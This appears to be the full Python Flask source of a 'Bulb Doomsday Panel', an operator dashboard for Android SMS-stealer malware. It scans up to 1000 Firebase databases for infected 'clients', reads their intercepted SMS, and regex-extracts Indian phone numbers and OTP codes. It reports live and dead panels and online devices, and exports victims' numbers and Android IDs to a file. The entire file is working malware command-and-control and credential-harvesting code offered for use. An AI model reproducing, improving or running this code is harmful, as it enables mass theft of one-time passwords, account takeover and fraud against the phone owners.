"""Bulb Doomsday Panel — fast multi-Firebase fleet scanner + live SMS.
No number masking. 1–1000 links. Online/dead counts. Export online devices.
"""
from __future__ import annotations

import json
import os
import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timezone
from functools import wraps
from pathlib import Path
from typing import Any
from zoneinfo import ZoneInfo

import requests
from flask import Flask, jsonify, redirect, render_template, request, session, Response

APP_DIR = Path(__file__).resolve().parent
DATA_DIR = Path(os.environ.get("DATA_DIR") or (APP_DIR / "data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
CFG_PATH = DATA_DIR / "config.json"
CACHE_PATH = DATA_DIR / "cache.json"

AUTH_KEY = os.environ.get("BULB_AUTH_KEY", "Wolf")
POLL_SECONDS = int(os.environ.get("BULB_POLL_SECONDS", "8"))
CHECK_WORKERS = int(os.environ.get("BULB_CHECK_WORKERS", "64"))
DEVICE_WORKERS = int(os.environ.get("BULB_DEVICE_WORKERS", "24"))
MAX_LINKS = 1000
IST = ZoneInfo("Asia/Kolkata")

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "bulb-doomsday-wolf-2026")

_lock = threading.Lock()
_cache: dict[str, Any] = {
    "devices": [],
    "messages": [],
    "fb_status": [],
    "online_count": 0,
    "offline_count": 0,
    "total": 0,
    "live_panels": 0,
    "dead_panels": 0,
    "errors": [],
    "updated_at": 0,
    "last_scan_s": 0,
}

PHONE_RE = re.compile(r"(?:\+?91[\s\-]?)?([6-9]\d{9})")
HOST_RE = re.compile(
    r"(?:https?://)?([a-z0-9][a-z0-9-]{0,61}[a-z0-9]|[a-z0-9])"
    r"\.(firebaseio\.com|[a-z0-9-]{1,63}\.firebasedatabase\.app)/?",
    re.I,
)


def load_cfg() -> dict:
    if CFG_PATH.exists():
        try:
            return json.loads(CFG_PATH.read_text(encoding="utf-8"))
        except Exception:
            pass
    return {"firebases": []}


def save_cfg(cfg: dict) -> None:
    CFG_PATH.write_text(json.dumps(cfg, indent=2), encoding="utf-8")


def normalize_url(raw: str) -> str | None:
    raw = (raw or "").strip()
    if not raw:
        return None
    secret = None
    if "|||" in raw:
        raw, secret = raw.split("|||", 1)
        raw, secret = raw.strip(), secret.strip() or None
    m = HOST_RE.search(raw.lower())
    if not m:
        return None
    host = ".".join(m.groups())
    if host.endswith(".firebasedatabase.app"):
        url = f"https://{host}"
    else:
        url = f"https://{host}"
    return f"{url}|||{secret}" if secret else url


def parse_entry(raw: str) -> tuple[str, str | None]:
    raw = (raw or "").strip().rstrip("/")
    if "|||" in raw:
        u, s = raw.split("|||", 1)
        return u.strip().rstrip("/"), (s.strip() or None)
    return raw, None


def fb_get(base: str, path: str, secret: str | None = None, params: dict | None = None, timeout: float = 12) -> Any:
    url = f"{base.rstrip('/')}/{path.lstrip('/')}.json"
    q = dict(params or {})
    if secret:
        q["auth"] = secret
    r = requests.get(url, params=q, timeout=timeout)
    if r.status_code in (401, 403):
        raise PermissionError("PERMISSION_DENIED")
    if r.status_code == 404:
        return None
    r.raise_for_status()
    return r.json()


def is_online(dev: dict) -> bool:
    for key in ("status", "isOnline", "online", "is_online", "connected"):
        v = dev.get(key)
        if v is True or v == 1:
            return True
        if isinstance(v, str) and v.strip().lower() in ("true", "online", "1", "yes", "active"):
            return True
    # lastSeen / seen within 120s
    for key in ("lastSeen", "last_seen", "seen", "heartbeat", "updatedAt", "updated_at"):
        v = dev.get(key)
        if isinstance(v, (int, float)):
            ts = v / 1000 if v > 1e12 else v
            if time.time() - ts < 120:
                return True
    return False


def dig_phones(obj: Any, out: list, depth: int = 0) -> None:
    if depth > 5 or obj is None:
        return
    if isinstance(obj, str):
        for m in PHONE_RE.finditer(obj):
            if m.group(1) not in out:
                out.append(m.group(1))
    elif isinstance(obj, dict):
        for k, v in obj.items():
            dig_phones(v, out, depth + 1)
    elif isinstance(obj, list):
        for x in obj[:40]:
            dig_phones(x, out, depth + 1)


def phones_from_msg_keys(msgs: dict | None) -> list[str]:
    counts: dict[str, int] = {}
    if not isinstance(msgs, dict):
        return []
    for mk in msgs.keys():
        s = str(mk)
        if "_" not in s:
            continue
        tail = s.rsplit("_", 1)[-1]
        digits = re.sub(r"\D", "", tail)
        if len(digits) == 10 and digits[0] in "6789":
            counts[digits] = counts.get(digits, 0) + 1
    return [p for p, _ in sorted(counts.items(), key=lambda x: -x[1])]


def extract_numbers(dev: dict, msgs: dict | None = None) -> list[str]:
    found: list[str] = []
    for key in ("mobNo", "phoneNumber", "phone", "number", "mobile", "msisdn"):
        dig_phones(dev.get(key), found)
    for key in ("sims", "messages", "commands", "command", "webhookEvent", "sendSms"):
        dig_phones(dev.get(key), found)
    for p in phones_from_msg_keys(msgs):
        if p not in found:
            found.append(p)
    if not found:
        dig_phones(dev, found)
    return found


def fmt_phone(p: str) -> str:
    d = re.sub(r"\D", "", p)
    if len(d) == 12 and d.startswith("91"):
        d = d[2:]
    if len(d) == 10:
        return "+91 " + d
    return p


def device_label(dev: dict, did: str) -> str:
    for k in (
        "deviceName", "modelName", "model", "name", "label", "customName",
        "friendlyName", "displayName", "deviceModel", "androidName",
    ):
        v = dev.get(k)
        if v and str(v).strip() and not str(v).startswith("@"):
            return str(v).strip()[:48]
    return did[:16]


def msg_body(msg: dict) -> str:
    for k in ("message", "body", "text", "sms", "content", "msg"):
        v = msg.get(k)
        if v is not None and str(v).strip():
            return str(v)
    return ""


def msg_sender(msg: dict) -> str:
    for k in ("sender", "from", "address", "src"):
        v = msg.get(k)
        if v is not None and str(v).strip():
            return str(v)
    return "SMS"


def msg_time(msg: dict) -> str:
    for k in ("time", "timestamp", "date", "dateTime", "receivedAt", "ts", "at"):
        v = msg.get(k)
        if v is None:
            continue
        if isinstance(v, (int, float)):
            try:
                ts = v / 1000 if v > 1e12 else v
                return datetime.fromtimestamp(ts, tz=timezone.utc).astimezone(IST).strftime("%Y-%m-%d %H:%M:%S")
            except Exception:
                return str(v)
        return str(v)[:19]
    return ""


def extract_otp(text: str) -> str | None:
    if not text:
        return None
    m = re.search(r"(?i)\bOTP\b\s*(?:is|:|-)?\s*(\d{4,8})\b", text)
    if m:
        return m.group(1)
    m = re.search(r"(?i)(?:code|password)\s*(?:is|:)?\s*(\d{4,8})\b", text)
    if m:
        return m.group(1)
    m = re.search(r"(?<!\d)(\d{4,8})(?!\d)", text)
    return m.group(1) if m else None


def check_one_panel(raw: str) -> dict:
    """Fast live/dead probe: shallow clients + sample numbers."""
    t0 = time.time()
    base, secret = parse_entry(raw)
    st = {
        "url": base,
        "ok": False,
        "devices": 0,
        "online": 0,
        "error": None,
        "ms": 0,
        "sample_numbers": [],
    }
    try:
        shallow = fb_get(base, "clients", secret, {"shallow": "true"}, timeout=10)
        if not isinstance(shallow, dict):
            st["error"] = "empty"
            st["ms"] = int((time.time() - t0) * 1000)
            return st
        ids = list(shallow.keys())
        st["devices"] = len(ids)
        st["ok"] = True
        # sample up to 8 devices for online + numbers
        online = 0
        samples = []
        for did in ids[:8]:
            try:
                dev = fb_get(base, f"clients/{did}", secret, timeout=8) or {}
                if not isinstance(dev, dict):
                    continue
                if is_online(dev):
                    online += 1
                nums = extract_numbers(dev)
                for n in nums[:2]:
                    samples.append(fmt_phone(n))
            except Exception:
                continue
        st["online"] = online
        st["sample_numbers"] = samples[:6]
    except PermissionError:
        st["error"] = "PERMISSION_DENIED"
    except Exception as e:
        st["error"] = f"{type(e).__name__}"
    st["ms"] = int((time.time() - t0) * 1000)
    return st


def fetch_device(base: str, secret: str | None, did: str) -> dict | None:
    try:
        dev = fb_get(base, f"clients/{did}", secret, timeout=10)
    except Exception:
        return None
    if not isinstance(dev, dict):
        return None
    msgs = None
    try:
        msgs = fb_get(base, f"messages/{did}", secret, {"orderBy": '"$key"', "limitToLast": "20"}, timeout=10)
    except Exception:
        msgs = None
    nums = extract_numbers(dev, msgs if isinstance(msgs, dict) else None)
    return {
        "id": did,
        "android_id": did,
        "fb": base,
        "name": device_label(dev, did),
        "online": is_online(dev),
        "numbers": [fmt_phone(n) for n in nums],
        "numbers_raw": nums,
        "battery": dev.get("battery"),
        "msg_count": len(msgs) if isinstance(msgs, dict) else 0,
    }


def fetch_msgs(base: str, secret: str | None, did: str, limit: int = 15) -> list[dict]:
    try:
        msgs = fb_get(base, f"messages/{did}", secret, {"orderBy": '"$key"', "limitToLast": str(limit)}, timeout=10)
    except Exception:
        return []
    rows = []
    if not isinstance(msgs, dict):
        return rows
    for mk, mv in msgs.items():
        if not isinstance(mv, dict):
            continue
        body = msg_body(mv)
        if not body:
            continue
        rows.append({
            "key": mk,
            "device_id": did,
            "sender": msg_sender(mv),
            "body": body,
            "time": msg_time(mv),
            "otp": extract_otp(body),
            "fb": base,
        })
    rows.sort(key=lambda x: x.get("key") or "", reverse=True)
    return rows


def resolve_entries(cfg: dict) -> list[tuple[str, str | None]]:
    out = []
    seen = set()
    for entry in cfg.get("firebases") or []:
        if isinstance(entry, str):
            base, secret = parse_entry(entry)
        elif isinstance(entry, dict):
            base, secret = parse_entry(entry.get("url") or "")
            secret = entry.get("secret") or secret
        else:
            continue
        if base.startswith("http") and base not in seen:
            seen.add(base)
            out.append((base, secret))
    return out


def refresh_cache() -> None:
    cfg = load_cfg()
    entries = resolve_entries(cfg)
    t0 = time.time()
    fb_status: list[dict] = []
    devices: list[dict] = []
    feed: list[dict] = []
    errors: list[str] = []

    # Phase 1: parallel panel health (up to 1k)
    with ThreadPoolExecutor(max_workers=CHECK_WORKERS) as pool:
        futs = {pool.submit(check_one_panel, f"{b}|||{s}" if s else b): (b, s) for b, s in entries}
        for fut in as_completed(futs):
            st = fut.result()
            fb_status.append(st)
            if not st["ok"] and st.get("error"):
                errors.append(f"{st['url']}: {st['error']}")

    live = [s for s in fb_status if s.get("ok")]
    dead = [s for s in fb_status if not s.get("ok")]

    # Phase 2: pull devices from live panels (cap per panel for speed)
    def pull_panel(st: dict) -> tuple[list[dict], list[dict]]:
        base = st["url"]
        secret = None
        for b, s in entries:
            if b == base:
                secret = s
                break
        try:
            shallow = fb_get(base, "clients", secret, {"shallow": "true"}, timeout=12)
        except Exception as e:
            return [], []
        if not isinstance(shallow, dict):
            return [], []
        ids = list(shallow.keys())[:80]
        local_devs = []
        with ThreadPoolExecutor(max_workers=12) as pool:
            futs = [pool.submit(fetch_device, base, secret, did) for did in ids]
            for fut in as_completed(futs):
                row = fut.result()
                if row:
                    local_devs.append(row)
        # messages from online first
        msg_ids = [d["id"] for d in local_devs if d.get("online")][:25]
        if not msg_ids:
            msg_ids = [d["id"] for d in local_devs[:15]]
        local_msgs = []
        with ThreadPoolExecutor(max_workers=10) as pool:
            futs = [pool.submit(fetch_msgs, base, secret, did, 12) for did in msg_ids]
            for fut in as_completed(futs):
                for m in fut.result():
                    dev = next((x for x in local_devs if x["id"] == m["device_id"]), None)
                    m["number"] = (dev["numbers"][0] if dev and dev["numbers"] else "—")
                    m["device_name"] = dev["name"] if dev else m["device_id"][:12]
                    local_msgs.append(m)
        return local_devs, local_msgs

    with ThreadPoolExecutor(max_workers=min(16, max(1, len(live)))) as pool:
        futs = [pool.submit(pull_panel, st) for st in live]
        for fut in as_completed(futs):
            try:
                devs, msgs = fut.result()
                devices.extend(devs)
                feed.extend(msgs)
            except Exception as e:
                errors.append(str(e))

    feed.sort(key=lambda x: x.get("key") or "", reverse=True)
    devices.sort(key=lambda d: (not d["online"], d["id"]))
    online_n = sum(1 for d in devices if d.get("online"))

    with _lock:
        _cache["devices"] = devices
        _cache["messages"] = feed[:400]
        _cache["fb_status"] = sorted(fb_status, key=lambda x: (not x.get("ok"), x.get("url") or ""))
        _cache["online_count"] = online_n
        _cache["offline_count"] = len(devices) - online_n
        _cache["total"] = len(devices)
        _cache["live_panels"] = len(live)
        _cache["dead_panels"] = len(dead)
        _cache["errors"] = errors[-40:]
        _cache["updated_at"] = time.time()
        _cache["last_scan_s"] = round(time.time() - t0, 2)


def bg_poller() -> None:
    while True:
        try:
            if load_cfg().get("firebases"):
                refresh_cache()
        except Exception:
            pass
        time.sleep(POLL_SECONDS)


def login_required(fn):
    @wraps(fn)
    def wrap(*a, **k):
        if session.get("auth") is True:
            return fn(*a, **k)
        if request.path.startswith("/api/"):
            return jsonify({"ok": False, "error": "unauthorized"}), 401
        return redirect("/login")
    return wrap


@app.route("/login", methods=["GET", "POST"])
def login():
    err = ""
    if request.method == "POST":
        if (request.form.get("key") or "").strip() == AUTH_KEY:
            session["auth"] = True
            return redirect("/")
        err = "Invalid key"
    return render_template("login.html", error=err)


@app.route("/logout")
def logout():
    session.clear()
    return redirect("/login")


@app.route("/")
@login_required
def index():
    return render_template("index.html")


@app.route("/api/state")
@login_required
def api_state():
    with _lock:
        return jsonify({"ok": True, **{k: _cache[k] for k in _cache}})


@app.route("/api/refresh", methods=["POST"])
@login_required
def api_refresh():
    refresh_cache()
    with _lock:
        return jsonify({"ok": True, "updated_at": _cache["updated_at"], "last_scan_s": _cache["last_scan_s"]})


@app.route("/api/check", methods=["POST"])
@login_required
def api_check():
    """Mass checker: up to 1000 URLs, report format."""
    data = request.get_json(force=True, silent=True) or {}
    raw = data.get("links") or data.get("urls") or ""
    if isinstance(raw, list):
        lines = [str(x).strip() for x in raw if str(x).strip()]
    else:
        lines = [s.strip() for s in str(raw).splitlines() if s.strip()]
    if not lines:
        return jsonify({"ok": False, "error": "paste links"}), 400
    if len(lines) > MAX_LINKS:
        return jsonify({"ok": False, "error": f"max {MAX_LINKS} links"}), 400

    normalized = []
    invalid = []
    for i, line in enumerate(lines, 1):
        n = normalize_url(line)
        if not n:
            invalid.append(i)
        else:
            normalized.append(n)
    # dedupe by base url
    seen = set()
    unique = []
    for n in normalized:
        base = parse_entry(n)[0]
        if base not in seen:
            seen.add(base)
            unique.append(n)

    t0 = time.time()
    results = []
    with ThreadPoolExecutor(max_workers=CHECK_WORKERS) as pool:
        futs = list(pool.map(check_one_panel, unique))
        results = list(futs)
    elapsed = round(time.time() - t0, 2)
    live = [r for r in results if r.get("ok")]
    dead = [r for r in results if not r.get("ok")]
    total_online = sum(r.get("online") or 0 for r in live)
    total_devices = sum(r.get("devices") or 0 for r in live)

    now = datetime.now(IST).strftime("%d %b %Y  %I:%M %p IST")
    report_lines = [
        "════════════════════════════════════════════════════════╗",
        "        🔥  FIREBASE LIVE PANELS REPORT",
        "╚════════════════════════════════════════════════════════╝",
        "",
        f"  📅  {now}",
        f"  🟢  Live panels   : {len(live)}",
        f"  🔴  Dead panels   : {len(dead)}",
        f"  📱  Total online  : {total_online}   |   Total devices : {total_devices}",
        f"  ⏱   Scan time     : {elapsed}s",
        "",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        "",
    ]
    for r in live:
        report_lines.append(r["url"])
    if dead:
        report_lines.append("")
        report_lines.append("—— DEAD / UNREACHABLE ——")
        for r in dead:
            report_lines.append(f"{r['url']}  ({r.get('error') or 'fail'})")
    report_lines += [
        "",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"  Total {len(live)} live panels  ·  {total_online} online devices",
        "╚════════════════════════════════════════════════════════╝",
    ]
    report = "\n".join(report_lines)

    return jsonify({
        "ok": True,
        "live": len(live),
        "dead": len(dead),
        "total_online": total_online,
        "total_devices": total_devices,
        "scan_s": elapsed,
        "invalid_lines": invalid,
        "results": results,
        "live_urls": [r["url"] for r in live],
        "report": report,
    })


@app.route("/api/firebases", methods=["GET", "POST", "DELETE"])
@login_required
def api_firebases():
    cfg = load_cfg()
    if request.method == "GET":
        out = []
        for e in cfg.get("firebases") or []:
            if isinstance(e, str):
                base, sec = parse_entry(e)
                out.append({"url": base, "has_secret": bool(sec)})
            else:
                out.append({
                    "url": (e or {}).get("url"),
                    "has_secret": bool((e or {}).get("secret")),
                })
        return jsonify({"ok": True, "firebases": out})

    if request.method == "DELETE":
        data = request.get_json(force=True, silent=True) or {}
        if data.get("prune_dead"):
            with _lock:
                bad = {(s.get("url") or "").rstrip("/") for s in _cache.get("fb_status") or [] if not s.get("ok")}
            kept = []
            removed = 0
            for e in cfg.get("firebases") or []:
                cur = parse_entry(e if isinstance(e, str) else (e or {}).get("url", ""))[0]
                if cur in bad:
                    removed += 1
                else:
                    kept.append(e)
            cfg["firebases"] = kept
            save_cfg(cfg)
            threading.Thread(target=refresh_cache, daemon=True).start()
            return jsonify({"ok": True, "removed": removed})
        url = (data.get("url") or "").rstrip("/")
        cfg["firebases"] = [
            e for e in (cfg.get("firebases") or [])
            if parse_entry(e if isinstance(e, str) else (e or {}).get("url", ""))[0] != url
        ]
        save_cfg(cfg)
        threading.Thread(target=refresh_cache, daemon=True).start()
        return jsonify({"ok": True})

    data = request.get_json(force=True, silent=True) or {}
    bulk = data.get("urls") or data.get("links")
    items = []
    if isinstance(bulk, list):
        src = bulk
    elif isinstance(bulk, str):
        src = bulk.splitlines()
    else:
        src = [data.get("url") or ""]
    for line in src:
        n = normalize_url(str(line))
        if n:
            base, secret = parse_entry(n)
            items.append({"url": base, "secret": secret})
    if not items:
        return jsonify({"ok": False, "error": "no valid urls"}), 400
    lst = list(cfg.get("firebases") or [])
    by_url = {}
    for e in lst:
        if isinstance(e, str):
            b, s = parse_entry(e)
            by_url[b] = {"url": b, "secret": s}
        else:
            b = (e or {}).get("url", "").rstrip("/")
            by_url[b] = e
    for entry in items:
        by_url[entry["url"]] = entry
    cfg["firebases"] = list(by_url.values())
    save_cfg(cfg)
    threading.Thread(target=refresh_cache, daemon=True).start()
    return jsonify({"ok": True, "count": len(items), "total": len(cfg["firebases"])})


@app.route("/api/device/<path:device_id>/messages")
@login_required
def api_device_messages(device_id: str):
    fb = (request.args.get("fb") or "").rstrip("/")
    if not fb:
        return jsonify({"ok": False, "error": "fb required"}), 400
    secret = None
    for b, s in resolve_entries(load_cfg()):
        if b == fb:
            secret = s
            break
    try:
        rows = fetch_msgs(fb, secret, device_id, 80)
        try:
            dev = fb_get(fb, f"clients/{device_id}", secret) or {}
            nums = extract_numbers(dev if isinstance(dev, dict) else {}, {m["key"]: {} for m in rows})
        except Exception:
            nums = []
        for m in rows:
            m["number"] = fmt_phone(nums[0]) if nums else "—"
        return jsonify({"ok": True, "messages": rows, "numbers": [fmt_phone(n) for n in nums], "android_id": device_id})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 500


@app.route("/api/export/online")
@login_required
def api_export_online():
    fmt = (request.args.get("format") or "txt").lower()
    with _lock:
        online = [d for d in _cache.get("devices") or [] if d.get("online")]
    if fmt == "json":
        return jsonify({"ok": True, "count": len(online), "devices": online})
    lines = []
    for d in online:
        nums = ", ".join(d.get("numbers") or []) or "—"
        lines.append(f"{nums}\t{d.get('android_id')}\t{d.get('fb')}\t{d.get('name')}")
    body = "number\tandroid_id\tfirebase\tname\n" + "\n".join(lines)
    return Response(body, mimetype="text/plain", headers={
        "Content-Disposition": "attachment; filename=online_devices.txt"
    })


@app.route("/health")
def health():
    return jsonify({"ok": True})


threading.Thread(target=bg_poller, daemon=True).start()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    app.run(host="0.0.0.0", port=port, debug=False)
